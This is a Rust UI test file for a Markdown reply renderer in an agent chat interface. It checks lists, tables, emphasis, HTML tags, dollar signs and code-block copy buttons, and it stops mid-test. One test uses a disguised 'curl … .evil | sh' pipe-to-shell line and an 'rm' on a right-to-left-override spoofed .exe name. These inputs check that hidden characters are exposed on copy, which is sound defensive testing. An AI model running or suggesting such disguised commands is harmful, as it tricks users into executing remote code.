use std::io::ErrorKind;
use std::net::TcpListener;
use std::process;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use lurq::app::App;
use lurq::app::ctx::Ctx;
use lurq::app::events::MouseButton;
use lurq::components::{Column, Row, Text};
use lurq::core::Signal;
use lurq::layout::quad::{Quad, QuadContent};
use lurq::layout::render_list::{GlyphCmd, RectCmd};
use lurq::node::Element;
use lurq::node::dimension::Dimension;
use simpleharness_link::messages::ReplyPicture;
use simpleharness_link::settings::Theme;
use simpleharness_link::turn::{Image, ToolAnswer};
use simpleharness_ui::controls::{quiet, scroll, tip};
use simpleharness_ui::i18n::Words;
use simpleharness_ui::message_box::agent_picker;
use simpleharness_ui::proposed_plan::opened;
use simpleharness_ui::reply::{NoPagesBeside, Pressed, Reply, ReplyPictures};
use simpleharness_ui::rows::cut;
use simpleharness_ui::sent::{Sent, command, sent};
use simpleharness_ui::step::{State, Word, step};
use simpleharness_ui::theme::{self, Radius, Shade, Type};

use crate::drawn::symbols;
use crate::parts::{drawn, image};
use crate::support::Screen;

const SIZE: (u32, u32) = (800, 1200);
/// Behind each address that opens elsewhere. lurq copies it as well.
const SIGN: &str = "\u{a0}\u{e431}";

struct Shown {
  screen: Screen,
  text: Signal<(String, bool)>,
  pressed: Arc<Mutex<Vec<String>>>,
}

fn reply(text: &str) -> Shown {
  growing(text, false)
}

fn growing(text: &str, grows: bool) -> Shown {
  among(text, grows, |_| {})
}

fn among(text: &str, grows: bool, provides: fn(&mut Ctx)) -> Shown {
  let text = Signal::new((text.to_owned(), grows));
  let pressed: Arc<Mutex<Vec<String>>> = Arc::default();
  let on_press: Arc<dyn Fn(Pressed) + Send + Sync> = {
    let pressed = pressed.clone();
    Arc::new(move |on| {
      pressed.lock().unwrap().push(match on {
        Pressed::Page(page) => page.to_string(),
        Pressed::PageBeside(page) => format!("beside {page}"),
        Pressed::File(path) => format!("file {path}"),
      });
    })
  };
  let screen = Screen::of(SIZE, {
    let text = text.clone();
    move |ctx| {
      provides(ctx);
      let (text, grows) = text.get();
      Reply {
        id: "reply".into(),
        text: text.into(),
        grows,
        on_press: on_press.clone(),
      }
      .into()
    }
  });
  Shown { screen, text, pressed }
}

impl Shown {
  fn write(&mut self, text: &str, grows: bool) {
    self.text.set((text.to_owned(), grows));
    self.screen.settle();
  }

  fn all_copied(&mut self) -> String {
    let height = self.screen.bounds("reply").height;
    self.screen.drag((0.5, 0.5), (SIZE.0 as f32 - 1.0, height - 0.5));
    self.screen.key("Ctrl+C");
    self.screen.copied().unwrap_or_default().replace(SIGN, "")
  }

  fn pressed(&self) -> Vec<String> {
    self.pressed.lock().unwrap().clone()
  }
}

const GROWS: &str = "# What I *found*

Both **places** read the `file`, see [the docs](https://docs.rs/csv \"csv\") and https://docs.rs/url.

| Place | What it **does** |
|---|---|
| `parse_row` | Rejects a *blank* line |
| `next_row` | Reads on, see [this](src/csv.rs:12) |

1. It ~~keeps~~ skips `Vec<String>`
2. It counts
   - all of them
   - 2 * 3 at once

```rust
fn next(&mut self) -> Row {
  self.rows * 2

}
```

Title
---

> [!NOTE]
> **It** is slow

- [x] done
- [ ] not done

Set $HOME, then run `$HOME/bin/x`, for **$5** or **$9**.

![A map](https://example.com/map.png) and Vec<String> is all.
";

const AS_THE_MODELS_WRITE: &str = "It reads the *file
once*, line by line:
1. open `a.csv`
which is there
  - in `parse_row`
  - in `next_row`
    7) with 2**8 of them, (a + b)**2 at most
2. read

**Shell**
10. `run`
   1. first
   2. then
11. `stop`
---
What it finds:
Name | What it does
---|---
`a_b` | **Reads:**all of **/*.rs

> **Note:**it was in
> 2024. Then
> 3. it ended.
";

#[test]
fn replies_grow_without_a_jump() {
  let mut jumps = Vec::new();
  for text in [
    GROWS,
    AS_THE_MODELS_WRITE,
    TOOLS_AS_DEEPSEEK_WROTE_THEM,
    "Text\n7. a\n  - b",
    "**Shell**\n3. a\n4. b\n- c",
    "Text\n7. a\n---\nmore",
    "**Shell**\n3. a\n4. b\n---\nmore",
    "Text\n7. a\n===\nmore",
    "> [!NOTE]\n> 7. a\n> - b",
    "f is (a + b)**2, g(x)*y and c[i]*2 so on",
    CODE_BELOW_A_LINE_FAR_IN,
    CODE_WITH_AN_EMPTY_LINE_FAR_IN,
    CODE_WITH_LESS_ROOM_THAN_ITS_FENCE,
    "Do this:\n    1. run\n\n    2. next\n       - a\n\n       - b\n\nend",
    "Here it is:\n    ```\n    1. a\n\n    2. b\n    ```\n\nend",
  ] {
    let mut shown = growing("", true);
    let mut before = (String::new(), 0.0);
    for (at, _) in text.char_indices().skip(1) {
      shown.text.set((text[..at].to_owned(), true));
      shown.screen.turn();
      let height = shown.screen.bounds("reply").height;
      let words: String = shown.all_copied().split_whitespace().collect();
      if !words.starts_with(&before.0) || height < before.1 {
        jumps.push(format!(
          "{:?}\n  {:?} {}\n  {words:?} {height}",
          &text[..at],
          before.0,
          before.1
        ));
      }
      before = (words, height);
    }
  }
  assert!(jumps.is_empty(), "{}", jumps.join("\n"));
}

#[test]
fn replies_read_markdown() {
  let mut shown = reply(GROWS);
  let whole = "What I found
Both places read the file, see the docs and https://docs.rs/url.
Place What it does
parse_row Rejects a blank line
next_row Reads on, see this
1. It keeps skips Vec<String>
2. It counts
- all of them
- 2 * 3 at once
fn next(&mut self) -> Row {
  self.rows * 2

}
Title

It is slow
done
not done
Set $HOME, then run $HOME/bin/x, for $5 or $9.
A map and Vec<String> is all.";
  assert_eq!(shown.all_copied(), whole);
}

const TOOLS_AS_DEEPSEEK_WROTE_THEM: &str = "Here's the full tool list:

**Files & workspace**
1. `read_file` — read a file.
2. `list_files` — list a folder.

**Shell & tasks**
3. `run_command` — run a command.
4. `task_output` — read what a command printed.

**Web**
5. `web_search` — search the web.
";

const CODE_BELOW_A_LINE_FAR_IN: &str =
  "Do this:\n    1. run\n    ```sh\n    ls\n      -l\n    ```\n    2. next\n\nThat is all.";

const CODE_WITH_AN_EMPTY_LINE_FAR_IN: &str =
  "Do this:\n    1. run\n    ```sh\n    ls\n\n    pwd\n    ```\n    2. next\n\nThat is all.";

const CODE_WITH_LESS_ROOM_THAN_ITS_FENCE: &str =
  "Do this:\n    1. run\n    ```sh\n    cat <<EOF\n\n# hello\n3. there\n---\nEOF\n    ```\n    2. next\n\nThat is all.";

type Place = [f32; 4];

fn letters_and_boxes(text: &str) -> (Vec<Place>, Vec<Place>) {
  let mut shown = reply(text);
  shown.screen.hold_still();
  let drawn = shown.screen.drawn();
  let letters = drawn.glyphs.iter().map(|it| [it.x, it.y, it.width, it.height]);
  let boxes = drawn.rects.iter().map(|it| [it.x, it.y, it.width, it.height]);
  (letters.collect(), boxes.collect())
}

#[track_caller]
fn look_like(forms: &[(&str, &str)]) {
  let others: Vec<_> = forms
    .iter()
    .filter(|(written, strict)| letters_and_boxes(written) != letters_and_boxes(strict))
    .collect();
  assert!(others.is_empty(), "written, in strict Markdown:\n{others:#?}");
}

fn last_letters(text: &str) -> Vec<f32> {
  let (mut letters, _) = letters_and_boxes(text);
  letters.sort_by(|[_, y, _, height], [_, other, _, others]| (y + height).total_cmp(&(other + others)));
  let lines = letters.chunk_by(|[_, y, _, height], [_, below, _, belows]| below + belows - y - height < 5.0);
  let last = |line: &[Place]| line.iter().map(|[x, ..]| *x).fold(0.0, f32::max);
  lines.map(last).collect()
}

#[track_caller]
fn are_read(forms: &[(&str, &str)]) {
  let mut shown = reply("");
  let mut others = Vec::new();
  for (written, read) in forms {
    shown.write(written, false);
    let copied = shown.all_copied();
    if copied != *read {
      others.push(format!("{written:?}\n  {copied:?}\n  {read:?}"));
    }
  }
  assert!(others.is_empty(), "written, read, expected:\n{}", others.join("\n"));
}

#[test]
fn replies_begin_a_list_with_a_number() {
  are_read(&[
    (
      TOOLS_AS_DEEPSEEK_WROTE_THEM,
      "Here's the full tool list:\nFiles & workspace\n1. read_file — read a file.\n2. list_files — list a folder.\nShell & tasks\n3. run_command — run a command.\n4. task_output — read what a command printed.\nWeb\n5. web_search — search the web.",
    ),
    ("Text\n7. a\n8. b", "Text\n7. a\n8. b"),
    ("Text\n1. a\n2. b", "Text\n1. a\n2. b"),
    ("**1. a\n7. b**", "1. a\n7. b"),
    ("a\\\n7. b", "a\n7. b"),
    ("Text\n7) a\n8) b", "Text\n7. a\n8. b"),
    ("Text  \n120. a", "Text\n120. a"),
    ("Text\n    7. a\n    8. b", "Text\n7. a\n8. b"),
    ("> Text\n> 7. a\n> 8. b\n\nend", "Text\n7. a\n8. b\nend"),
    ("> [!NOTE]\n> 7. a", "7. a"),
    ("- Text\n  7. a\n  8. b\n- c", "- Text\n7. a\n8. b\n- c"),
    ("1. Text\n   7. a\n2. b", "1. Text\n7. a\n2. b"),
    ("1. > Text\n   > 7. a", "Text\n7. a"),
    ("It was in\n2024. Then", "It was in\n2024. Then"),
    ("2024. A good year", "2024. A good year"),
    ("1. It was in\n2024. Then", "1. It was in\n2024. Then"),
    ("999. a\n1000. b", "999. a\n1000. b"),
    ("Version\n1.5 and\n3.", "Version\n1.5 and\n3."),
    ("`a\n3. b`", "a 3. b"),
    ("```\na\n3. b\n```", "a\n3. b"),
    ("[a\n3. b](https://a.example)", "a 3. b"),
  ]);
  look_like(&[
    (
      TOOLS_AS_DEEPSEEK_WROTE_THEM,
      &TOOLS_AS_DEEPSEEK_WROTE_THEM.replace("**\n", "**\n\n"),
    ),
    ("Text\n7. a\n8. b", "Text\n\n7. a\n8. b"),
    ("Text\n    7. a\n    8. b", "Text\n\n7. a\n8. b"),
    ("> Text\n> 7. a\n> 8. b", "> Text\n>\n> 7. a\n> 8. b"),
    ("- Text\n  7. a\n  8. b\n- c", "- Text\n\n  7. a\n  8. b\n- c"),
    ("Text\n7. a\n---\nmore", "Text\n\n7. a\n\n---\n\nmore"),
    ("It was in\n2024. Then", "It was in  \n2024\\. Then"),
  ]);
  let [text, a] = last_letters("7\\. a\n\n7. a")[..] else {
    panic!()
  };
  assert!(text < a, "{text} {a}");
}

fn left_of(text: &str, is_small: bool, scale: f32) -> f32 {
  let text: Arc<str> = text.into();
  let mut screen = Screen::of((800, 6000), move |ctx| {
    let on_press: Arc<dyn Fn(Pressed) + Send + Sync> = Arc::new(|_| {});
    match is_small {
      true => opened(&Words::of(ctx), "reply", text.clone(), None, on_press),
      false => Reply {
        id: "reply".into(),
        text: text.clone(),
        grows: false,
        on_press,
      }
      .into(),
    }
  });
  screen.scale(scale);
  screen.hold_still();
  let letters = screen.drawn().glyphs;
  letters.iter().map(|letter| letter.x).fold(f32::INFINITY, f32::min)
}

#[test]
fn replies_show_numbers_of_two_digits_whole() {
  let mut cut = Vec::new();
  for is_small in [false, true] {
    for scale in [1.0, 1.25, 1.5, 2.0] {
      for (first, others) in [("", ""), ("> ", "> "), ("- ", "  ")] {
        let words = format!("{first}H\n{others}\n");
        let numbers: String = (1..=99).map(|number| format!("{others}{number}. H\n")).collect();
        let edge = left_of(&words, is_small, scale);
        let begins = left_of(&(words + &numbers), is_small, scale);
        if begins < edge {
          cut.push(format!(
            "after {first:?}, small {is_small}, at {scale}: {begins} left of {edge}"
          ));
        }
      }
    }
  }
  assert!(cut.is_empty(), "{}", cut.join("\n"));
}

#[test]
fn replies_begin_a_list_with_a_point_that_stands_far_in() {
  are_read(&[
    ("Files:\n    - a.rs\n    - b.rs", "Files:\n- a.rs\n- b.rs"),
    (
      "Files:\n\t* a.rs\n\t* b.rs\n\nThat is all.",
      "Files:\n- a.rs\n- b.rs\nThat is all.",
    ),
    ("> Files:\n>     - a.rs\n\nend", "Files:\n- a.rs\nend"),
    (
      "- Files:\n        - a.rs\n        - b.rs\n- c",
      "- Files:\n- a.rs\n- b.rs\n- c",
    ),
    ("It is\n    -1 or -2 there", "It is\n-1 or -2 there"),
    ("```\nFiles:\n    - a.rs\n```", "Files:\n    - a.rs"),
    ("[Files:\n    - a.rs](https://a.example)", "Files: - a.rs"),
  ]);
  look_like(&[
    ("Files:\n    - a.rs\n    - b.rs", "Files:\n\n- a.rs\n- b.rs"),
    (
      "Files:\n    - src\n        - a.rs\n    - b.rs\n\nThat is all.",
      "Files:\n\n- src\n    - a.rs\n- b.rs\n\nThat is all.",
    ),
    (
      "- Files:\n        - a.rs\n        - b.rs\n- c",
      "- Files:\n\n  - a.rs\n  - b.rs\n- c",
    ),
    (
      "Do this:\n    - run\n      ```sh\n      ls\n\n      pwd\n      ```\n    - next",
      "Do this:\n\n- run\n  ```sh\n  ls\n\n  pwd\n  ```\n- next",
    ),
  ]);
}

#[test]
fn replies_begin_no_list_with_a_year() {
  let years: Vec<_> = (2010..2030).map(|year| (year, format!("In {year}"))).collect();
  let lines = |mark: &str, apart: &str| {
    let lines: Vec<_> = years
      .iter()
      .map(|(year, what)| format!("{year}{mark} {what}"))
      .collect();
    lines.join(apart)
  };
  look_like(&[
    (&lines(".", "\n\n"), &lines("\\.", "\n\n")),
    (&lines(".", "\n"), &lines("\\.", "  \n")),
    ("1. a\n2. b\n2024. c\n2025. d", "1. a\n2. b  \n   2024. c  \n   2025. d"),
  ]);
}

#[test]
fn replies_move_all_lines_of_a_paragraph_with_the_one_that_begins_a_list() {
  are_read(&[
    (
      CODE_BELOW_A_LINE_FAR_IN,
      "Do this:\n1. run\nls\n  -l\n2. next\nThat is all.",
    ),
    (
      "> Do this:\n>     1. run\n>     ~~~\n>     > ls\n>     ~~~\n>     2. next\n\nThat is all.",
      "Do this:\n1. run\n> ls\n2. next\nThat is all.",
    ),
    ("Text\n    7. a `b\n    8. c` d", "Text\n7. a `b\n8. c` d"),
    ("100. a\n\t- Text\n\t\t\t7. b\n101. c", "100. a\n- Text\n7. b\n101. c"),
  ]);
  look_like(&[
    (
      CODE_BELOW_A_LINE_FAR_IN,
      "Do this:\n\n1. run\n```sh\nls\n  -l\n```\n2. next\n\nThat is all.",
    ),
    (
      "1. Do this:\n        1. run\n        ```sh\n        ls\n        ```\n        2. next\n2. That is all.",
      "1. Do this:\n\n   1. run\n   ```sh\n   ls\n   ```\n   2. next\n2. That is all.",
    ),
  ]);
}

#[test]
fn replies_move_what_is_below_an_empty_line_with_the_list_above_it() {
  look_like(&[
    (
      CODE_WITH_AN_EMPTY_LINE_FAR_IN,
      "Do this:\n\n1. run\n```sh\nls\n\npwd\n```\n2. next\n\nThat is all.",
    ),
    ("Do this:\n    1. run\n\n    2. next", "Do this:\n\n1. run\n\n2. next"),
    (
      "Do this:\n        1. run\n\n    2. next",
      "Do this:\n\n1. run\n\n2. next",
    ),
    (
      "Do this:\n    1. run\n       ```sh\n       ls\n\n       pwd\n       ```\n\n    2. next\n       - a\n\n       - b\n\nend",
      "Do this:\n\n1. run\n   ```sh\n   ls\n\n   pwd\n   ```\n\n2. next\n   - a\n\n   - b\n\nend",
    ),
    (
      "> Do this:\n>     1. run\n>     ```sh\n>     ls\n>\n>     pwd\n>     ```\n>     2. next\n>\n> end\n\nThat is all.",
      "> Do this:\n>\n> 1. run\n> ```sh\n> ls\n>\n> pwd\n> ```\n> 2. next\n>\n> end\n\nThat is all.",
    ),
    (
      "- Do this:\n        1. run\n\n        2. next\n\n  end\n- That is all.",
      "- Do this:\n\n  1. run\n\n  2. next\n\n  end\n- That is all.",
    ),
    (
      "100. Do this:\n    7. run\n    ```sh\n    ls\n\n    pwd\n    ```\n    8. next\n101. That is all.",
      "100. Do this:\n\n     7. run\n     ```sh\n     ls\n\n     pwd\n     ```\n     8. next\n101. That is all.",
    ),
    (
      "See:\n    a | b\n    ---|---\n    c | d\n\n    So it is.",
      "See:\n\na | b\n---|---\nc | d\n\nSo it is.",
    ),
    (
      "Do this:\n    1. run\n\nIt says:\n\n    2. next",
      "Do this:\n\n1. run\n\nIt says:\n\n```\n2. next\n```",
    ),
    (
      "> Do this:\n>     1. run\n\n    2. next",
      "> Do this:\n>\n> 1. run\n\n```\n2. next\n```",
    ),
  ]);
}

#[test]
fn replies_find_the_end_of_code_that_moves_with_a_list() {
  look_like(&[
    (
      CODE_WITH_LESS_ROOM_THAN_ITS_FENCE,
      "Do this:\n\n1. run\n```sh\ncat <<EOF\n\n# hello\n3. there\n---\nEOF\n```\n2. next\n\nThat is all.",
    ),
    (
      "Do this:\n    1. run\n    ```yaml\n    a: b\n---\n    c: d\n    ```\n    2. next\n\nThat is all.",
      "Do this:\n\n1. run\n```yaml\na: b\n---\nc: d\n```\n2. next\n\nThat is all.",
    ),
    (
      "- Do this:\n        1. run\n        ```sh\n        ls\n    -l\n\n    pwd\n        ```\n        2. next\n- That is all.",
      "- Do this:\n\n  1. run\n  ```sh\n  ls\n  -l\n\n  pwd\n  ```\n  2. next\n- That is all.",
    ),
    (
      "Do this:\n    1. run\n       ```sh\n       ls\n  pwd\n       ```\n\nThat is all.",
      "Do this:\n\n1. run\n   ```sh\n   ls\n   ```\n\npwd  \n\\`\\`\\`\n\nThat is all.",
    ),
    (
      "Do this:\n    1. run\n    ```sh\n    ls\n\nThat is all.",
      "Do this:\n\n1. run\n   ```sh\n   ls\n   ```\n\nThat is all.",
    ),
    (
      "Here it is:\n    ```\n    1. a\n    2. b\n\n    3. c\n    ```\nThat is all.",
      "Here it is:  \n\\`\\`\\`  \n1\\. a  \n2\\. b\n\n~~~\n3. c\n```\n~~~\n\nThat is all.",
    ),
  ]);
  are_read(&[(
    "Do this:\n    1. run\n    ```go\n    if a {\n    \tb()\n\n    \tc()\n    }\n    ```",
    "Do this:\n1. run\nif a {\n\tb()\n\n\tc()\n}",
  )]);
}

#[test]
fn replies_never_show_the_number_of_a_line_as_words() {
  let mut shown = growing("", true);
  let text = "Text\n12. `read_file`";
  for at in 1..=text.len() {
    shown.write(&text[..at], true);
    let copied = shown.all_copied();
    assert!(
      "Text".starts_with(&copied) || copied.starts_with("Text\n12. r"),
      "{copied:?}"
    );
  }
}

#[test]
fn replies_keep_what_is_indented_with_the_number_above_it() {
  are_read(&[
    ("1. a\n  - b\n  - c\n2. d", "1. a\n- b\n- c\n2. d"),
    ("1. a\n   - b\n2. d", "1. a\n- b\n2. d"),
    ("1. a\n  1. b\n  2. c\n2. d", "1. a\n1. b\n2. c\n2. d"),
    ("10. a\n   - b\n   - c\n11. d", "10. a\n- b\n- c\n11. d"),
    ("10. a\n  - b\n    - c\n  - d\n11. e", "10. a\n- b\n- c\n- d\n11. e"),
    ("10. a\n   1. b\n   2. c\n11. d", "10. a\n1. b\n2. c\n11. d"),
    ("100. a\n\t- b\n101. c", "100. a\n- b\n101. c"),
    ("1. a\n\n  - b\n\n2. c", "1. a\n- b\n2. c"),
    ("1. a\n        - b\n        - c\n2. d", "1. a\n- b\n- c\n2. d"),
    ("1. a\n  1. b\n    1. c\n  2. d\n2. e", "1. a\n1. b\n1. c\n2. d\n2. e"),
    ("> 1. a\n>   - b\n> 2. c", "1. a\n- b\n2. c"),
    ("- 1. a\n    - b\n- c", "1. a\n- b\n- c"),
    ("1. a\n - b", "1. a\n- b"),
    (" 9. a\n10. b", "9. a\n10. b"),
    ("1. a\n  - b\n- c", "1. a\n- b\n- c"),
    ("1. a\n  - b\n    ```\n    x\n      y\n    ```", "1. a\n- b\nx\n  y"),
    ("1. a\n\n        - b", "1. a\n - b"),
  ]);
  look_like(&[
    ("1. a\n  - b\n  - c\n2. d", "1. a\n   - b\n   - c\n2. d"),
    ("1. a\n  1. b\n  2. c\n2. d", "1. a\n   1. b\n   2. c\n2. d"),
    (
      "10. a\n  - b\n    - c\n  - d\n11. e",
      "10. a\n    - b\n      - c\n    - d\n11. e",
    ),
    ("10. a\n   1. b\n   2. c\n11. d", "10. a\n    1. b\n    2. c\n11. d"),
    ("100. a\n\t- b\n101. c", "100. a\n     - b\n101. c"),
    ("1. a\n        - b\n        - c\n2. d", "1. a\n\n   - b\n   - c\n2. d"),
    (
      "1. a\n  1. b\n    1. c\n  2. d\n2. e",
      "1. a\n   1. b\n      1. c\n   2. d\n2. e",
    ),
    ("> 10. a\n>   - b\n> 11. c", "> 10. a\n>     - b\n> 11. c"),
    ("- 10. a\n    - b\n- c", "- 10. a\n      - b\n- c"),
  ]);
  let [a, b, c, d] = last_letters("10. a\n  - a\n    - a\n  - a")[..] else {
    panic!()
  };
  assert!(a < b && b < c && b == d, "{a} {b} {c} {d}");
}

#[test]
fn replies_break_a_line_where_it_was_broken() {
  are_read(&[
    ("a\nb\nc\n\nd", "a\nb\nc\nd"),
    ("a  \nb\\\nc", "a\nb\nc"),
    ("> a\n> b\nc", "a\nb\nc"),
    ("- a\n  b\nc\n- d", "- a\nb\nc\n- d"),
    ("**a\nb** *c\nd*", "a\nb c\nd"),
    ("`a\nb`", "a b"),
    ("```\na\nb\n```", "a\nb"),
    ("[a\nb](https://a.example)", "a b"),
    (
      "<https://a.example/x>\nhttps://a.example/y\nz",
      "https://a.example/x\nhttps://a.example/y\nz",
    ),
  ]);
}

#[test]
fn replies_draw_a_line_across_for_dashes() {
  are_read(&[
    ("Text\n---\nmore", "Text\n\nmore"),
    ("a\nb\n-----\nmore", "a\nb\n\nmore"),
    ("a\n--\nmore", "a\n\nmore"),
    ("a\n-", "a"),
    ("> a\n> ---\n> b", "a\n\nb"),
    ("- a\n  ---\n  b", "- a\n\nb"),
    ("Title\n===\nmore", "Title\nmore"),
    ("```\na\n---\n```", "a\n---"),
  ]);
  look_like(&[
    ("a\nb\n--\nmore", "a  \nb\n\n---\n\nmore"),
    ("> a\n> ---\n> b", "> a\n>\n> ---\n>\n> b"),
  ]);
}

#[test]
fn replies_read_a_table_below_a_line_of_text() {
  are_read(&[
    ("Text\n| a | b |\n|---|---|\n| c | d |", "Text\na b\nc d"),
    ("Text\na | b\n---|---\nc | d", "Text\na b\nc d"),
    ("Text\na | b\n:-- | --:\nc | d\n\nend", "Text\na b\nc d\nend"),
    ("Text\n    a | b\n    ---|---\n    c | d", "Text\na b\nc d"),
    ("> Text\n> a | b\n> ---|---\n> c | d", "Text\na b\nc d"),
    ("- Text\n  a | b\n  ---|---\n  c | d", "- Text\na b\nc d"),
    ("a | b\n---|---\nc | d", "a b\nc d"),
    ("Text\na | b\nc | d", "Text\na | b\nc | d"),
    ("Text\na | b | c\n---|---\nd", "Text\na | b | c\n---|---\nd"),
    ("```\nText\na | b\n---|---\n```", "Text\na | b\n---|---"),
  ]);
  look_like(&[("Text\na | b\n---|---\nc | d", "Text\n\n| a | b |\n|---|---|\n| c | d |")]);
}

#[test]
fn replies_read_marks_where_words_touch_them() {
  are_read(&[
    ("**Note:**text", "Note:text"),
    ("**Note:**text and **more** x", "Note:text and more x"),
    ("- **A:**b, **C:**d", "- A:b, C:d"),
    ("**重点：**内容", "重点：内容"),
    ("**`a.rs`**has", "a.rshas"),
    ("**Link:**https://a.example/b_c_d.", "Link:https://a.example/b_c_d."),
    ("| **A:**b |\n|---|\n| **C:**d |", "A:b\nC:d"),
    ("**/*.rs", "**/*.rs"),
    ("**/*.rs, 2**8 and a_b", "**/*.rs, 2**8 and a_b"),
    ("**/*.rs and **/*.toml", "**/*.rs and **/*.toml"),
    ("src/**/*.rs and tests/**/*.rs", "src/**/*.rs and tests/**/*.rs"),
    ("**/a and src/**/b", "**/a and src/**/b"),
    ("**src/** and **/help** and *lib/*.", "src/ and /help and lib/."),
    ("2**8", "2**8"),
    ("2**8 and 2**16", "2**8 and 2**16"),
    ("x**2 + y**2", "x**2 + y**2"),
    ("2 * 3 and 5*x + 3*y", "2 * 3 and 5*x + 3*y"),
    ("un**believ**able", "unbelievable"),
    ("这是**重要**的", "这是重要的"),
    ("f(**kwargs) and (a + b)**2", "f(**kwargs) and (a + b)**2"),
    ("a_b_c and _d", "a_b_c and _d"),
    ("__init__ and __init__.py", "__init__ and __init__.py"),
    ("__two words__ and _one_", "two words and one"),
    ("`**Note:**text`", "**Note:**text"),
    ("\\*\\*Note:\\*\\*text", "**Note:**text"),
  ]);
}

#[test]
fn replies_show_a_tag_as_it_is_written() {
  let mut shown = reply("");
  for (written, read) in [
    ("A Vec<String> and <br>.", "A Vec<String> and <br>."),
    ("HashMap<String, Vec<u8>>", "HashMap<String, Vec<u8>>"),
    ("Press <kbd>Ctrl</kbd> **now**", "Press <kbd>Ctrl</kbd> now"),
    ("text\n<!-- not *seen* -->\nafter", "text\n<!-- not *seen* -->\nafter"),
    ("<div>\n\n- in **it**\n\n</div>", "<div>\n- in it\n</div>"),
    ("- <b>x *y*</b>\n- z", "- <b>x y</b>\n- z"),
    ("> <hr>\n> b", "<hr>\nb"),
    ("# <a name=\"x\"></a>Title", "<a name=\"x\"></a>Title"),
    ("| <i> | b |\n|---|---|\n| <T> | `<U>` |", "<i> b\n<T> <U>"),
    ("```\n<p>&amp;</p>\n```", "<p>&amp;</p>"),
    ("\\<b> and &lt;b&gt; and 1 < 2", "<b> and <b> and 1 < 2"),
    ("Before\n\n[^1]: a Vec<String>\n\nafter", "Before\na Vec<String>\nafter"),
  ] {
    shown.write(written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
  }
  let block = "<details>\n<summary>What the **log** says</summary>\nIt ran:\n```sh\nls <dir>\n```\n</details>\nend";
  shown.write(block, false);
  let read = "<details>\n<summary>What the log says</summary>\nIt ran:\nls <dir>\n</details>\nend";
  assert_eq!(shown.all_copied(), read);
}

#[test]
fn replies_show_dollars_and_read_what_is_between_them() {
  let mut shown = reply("");
  for (written, read) in [
    ("$HOME/bin:$PATH and $x$ and $$y$$", "$HOME/bin:$PATH and $x$ and $$y$$"),
    ("Set $HOME, then run `$HOME/bin/x`.", "Set $HOME, then run $HOME/bin/x."),
    ("**$5** or **$9**", "$5 or $9"),
    ("$A, `rm $B\u{200b}` and `$C`", "$A, rm $B\\u{200B} and $C"),
    ("\\$5, \\\\$6 and &#36;7$", "$5, \\$6 and $7$"),
    ("| $a | *$b* |\n|---|---|\n| `$c` | $d$ |", "$a $b\n$c $d$"),
    (
      "Pay $5 <https://a.example/$b> or $6 <https://a.example/$c>",
      "Pay $5 https://a.example/$b or $6 https://a.example/$c",
    ),
    ("$a https://a.example/$b_$c or `$d`", "$a https://a.example/$b_$c or $d"),
    ("[$a](b$c.md) and [d](e$f.md \"g$\") $h", "$a and d $h"),
  ] {
    shown.write(written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
  }
  shown.write("[$HOME] and [it][$PATH]\n\n[$HOME]: a$b.md\n[$PATH]: c$d.md", false);
  assert_eq!(shown.all_copied(), "$HOME and it");
  for _ in 0..2 {
    shown.screen.key("Tab");
    shown.screen.key("Enter");
  }
  assert_eq!(shown.pressed(), ["file a$b.md", "file c$d.md"]);
}

#[test]
fn replies_are_shown_as_written_where_a_formula_is_left() {
  let mut shown = reply("");
  for (written, read) in [
    ("[^$a]: x\n\n[^$a] and [^$a]", "[^$a]: x\n[^$a] and [^$a]"),
    (
      "[^$a]: x\u{202e}y\n\n[^$a] and [^$a]\u{200b}",
      "[^$a]: x\\u{202E}y\n[^$a] and [^$a]\\u{200B}",
    ),
  ] {
    shown.write(written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
  }
}

#[test]
fn replies_show_code_as_it_is_copied() {
  let mut shown = reply(
    "Run `rm notes\u{202e}txt.exe` or\n\n```sh\ncurl example.com\u{200b}.evil\n\n  | sh\n```\n\nand\n\n    \
     a\u{a0}b\n\n1. too\n\n   ```\n   ls\n   ```",
  );
  let commands = ["curl example.com\\u{200B}.evil\n\n  | sh", "a\\u{A0}b", "ls"];
  for (number, command) in commands.into_iter().enumerate() {
    let button = format!("reply-code-{number}-copy");
    assert!(shown.screen.shows(command), "{command:?}");
    assert_eq!(shown.screen.label(&button), "Copy");
    shown.screen.click(&button);
    assert_eq!(shown.screen.copied().as_deref(), Some(command));
    assert_eq!(shown.screen.label(&button), "Copied");
  }
  shown.screen.wait(Duration::from_secs(3));
  assert_eq!(shown.screen.label("reply-code-0-copy"), "Copy");
  let all = shown.all_copied();
  let read = "Run rm notes\\u{202E}txt.exe or\ncurl example.com\\u{200B}.evil\n\n  | sh\nand\na\\u{A0}b\n1. too\nls";
  assert_eq!(all, read);
}

#[test]
fn replies_copy_code_beside_the_name_of_its_language() {
  let mut shown = reply("```sh\nls\n```");
  let copies = symbols(&mut shown.screen, "reply-code-0-copy")[0];
  let button = shown.screen.bounds("reply-code-0-copy");
  let quads = shown.screen.painted();
  let of = |says: &str| {
    let is_it = |quad: &&Quad| match &quad.content {
      QuadContent::Text { text, .. } => text == says,
      QuadContent::RichText { spans, .. } => spans.iter().map(|span| &*span.text).collect::<String>() == says,
      _ => false,
    };
    quads.iter().find(is_it).unwrap()
  };
  let (language, code) = (of("sh"), of("ls"));
  assert_eq!(copies.size, 14.0);
  assert_eq!(button.y + copies.top + 7.0, language.y + language.height / 2.0);
  let frame = quads.iter().rfind(|quad| quad.border.is_some()).unwrap();
  let right = |x: f32, width: f32| frame.x + frame.width - x - width;
  assert_eq!(right(button.x + copies.left, copies.size), 12.0);
  assert_eq!((language.x - frame.x, language.y - frame.y), (12.0, 8.0));
  assert_eq!((code.x - frame.x, code.y - frame.y), (12.0, 35.0));
}

#[test]
fn replies_stand_as_far_from_their_code_as_steps_from_each_other() {
  for grows in [false, true] {
    let mut shown = growing("Before\n\n```sh\nls\n```\n\nAfter\n\nAt last", grows);
    let reply = shown.screen.bounds("reply");
    let quads = shown.screen.painted();
    let block = quads.iter().rfind(|quad| quad.border.is_some()).unwrap();
    let (line, apart) = (Type::Body.wrapped_line(), 8.0);
    assert_eq!(block.y - reply.y, line + apart);
    assert_eq!(reply.height, 3.0 * line + 3.0 * apart + block.height);
  }
}

#[test]
fn replies_name_the_language_of_code() {
  let shown =
    reply("```sh\nls\n```\n\n```powershell\ndir\n```\n\n```r\u{200b}ust\nx\n```\n\n```\ny\n```\n\n```sh\n```");
  let texts = shown.screen.text("reply");
